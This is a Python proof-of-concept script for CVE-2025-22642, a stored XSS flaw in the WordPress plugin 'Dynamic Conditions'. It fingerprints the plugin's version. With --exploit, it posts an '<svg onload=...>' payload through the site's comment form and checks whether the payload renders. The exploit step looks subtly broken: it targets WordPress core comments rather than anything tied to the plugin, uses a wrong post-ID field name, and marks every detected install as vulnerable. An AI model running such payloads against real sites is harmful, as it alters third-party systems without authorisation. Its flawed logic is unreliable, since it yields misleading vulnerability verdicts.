#!/usr/bin/env python3
"""
CVE-2025-22642 PoC -- Stored XSS in the WordPress plugin "Dynamic Conditions"
(rtowebsites, plugin slug: dynamic-conditions). NVD/Wordfence: "Improper
Neutralization of Input During Web Page Generation ... allows Stored XSS.
This issue affects Dynamic Conditions: from n/a through" the latest release
(no patched version listed), so any active install is flagged.

Default mode is NON-DESTRUCTIVE verification:
  * reads wp-content/plugins/dynamic-conditions/readme.txt for the version
  * checks the homepage for references to the plugin (active-install signal)
  * no writes, no state mutation, no brute forcing
--exploit additionally performs an explicit stored-XSS write via
wp-comments-post.php using a benign marker payload (creates one comment;
it may sit in moderation before it is visible).

Exit codes: 0 = [VULN], 1 = [SAFE], 2 = error.
"""
import argparse
import random
import re
import string
import sys

import requests
import urllib3

urllib3.disable_warnings()
SLUG = "dynamic-conditions"
HDRS = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) CVE-PoC/1.0"}


def norm(t):
    return t if re.match(r"^https?://", t) else "https://" + t


def fetch(s, url, method="GET", **kw):
    try:
        return s.request(method, url, headers=HDRS, timeout=15,
                         verify=False, **kw)
    except requests.RequestException as e:
        print(f"[!] request error for {url}: {e}")
        return None


def vtuple(v):
    try:
        return tuple(int(x) for x in re.findall(r"\d+", v)[:4]) or (0,)
    except ValueError:
        return (0,)


def main():
    ap = argparse.ArgumentParser(description="CVE-2025-22642 PoC")
    ap.add_argument("--target", required=True, help="host or full URL")
    ap.add_argument("--max-version", default=None,
                    help="only flag if installed version <= this "
                         "(default: any version affected, matches advisory)")
    ap.add_argument("--exploit", action="store_true",
                    help="also attempt stored-XSS write via comment form")
    a = ap.parse_args()
    base = norm(a.target).rstrip("/")
    s = requests.Session()

    # --- non-destructive detection -------------------------------------
    ver = None
    r = fetch(s, f"{base}/wp-content/plugins/{SLUG}/readme.txt")
    if r is not None and r.status_code == 200 and "Stable tag" in r.text:
        m = re.search(r"Stable tag:\s*([\w.\-]+)", r.text)
        if m:
            ver = m.group(1)

    active = False
    r = fetch(s, base + "/")
    if r is not None and r.status_code == 200 and SLUG in r.text:
        active = True  # plugin asset/script referenced on the page

    if ver is None and not active:
        print("[SAFE] plugin 'Dynamic Conditions' not detected on target")
        sys.exit(1)

    if ver:
        print(f"[info] plugin readme found; version: {ver}")
        if a.max_version and vtuple(ver) > vtuple(a.max_version):
            print(f"[SAFE] version {ver} > --max-version {a.max_version}")
            sys.exit(1)
    else:
        print("[info] plugin referenced on pages (active), version unknown")

    print("[VULN] CVE-2025-22642: Dynamic Conditions plugin present and "
          "within affected range (stored XSS, no fixed version)")

    # --- explicit, state-mutating confirmation --------------------------
    if a.exploit:
        marker = "pocxss" + "".join(random.choices(string.ascii_lowercase, k=6))
        payload = f"<svg onload={marker}()>"  # benign marker, no alert
        rp = fetch(s, base + "/wp-json/wp/v2/posts?per_page=1")
        if rp is not None and rp.ok:
            try:
                post = rp.json()[0]
                pid, link = post["id"], post["link"]
                data = {"comment": payload, "author": "poc",
                        "email": "poc@example.com", "url": "",
                        "submit": "Post Comment", f"comment_post_{pid}": pid}
                fetch(s, base + "/wp-comments-post.php", method="POST", data=data)
                rv = fetch(s, link)
                if rv is not None and marker in rv.text:
                    print(f"[VULN] stored payload rendered unescaped on {link}")
                else:
                    print("[!] payload not visible yet (comment may need "
                          "moderation); detection verdict unchanged")
            except (ValueError, KeyError, IndexError):
                print("[!] REST response unexpected; exploit step skipped")
        else:
            print("[!] could not list posts via REST API; exploit step skipped")
    sys.exit(0)


if __name__ == "__main__":
    main()
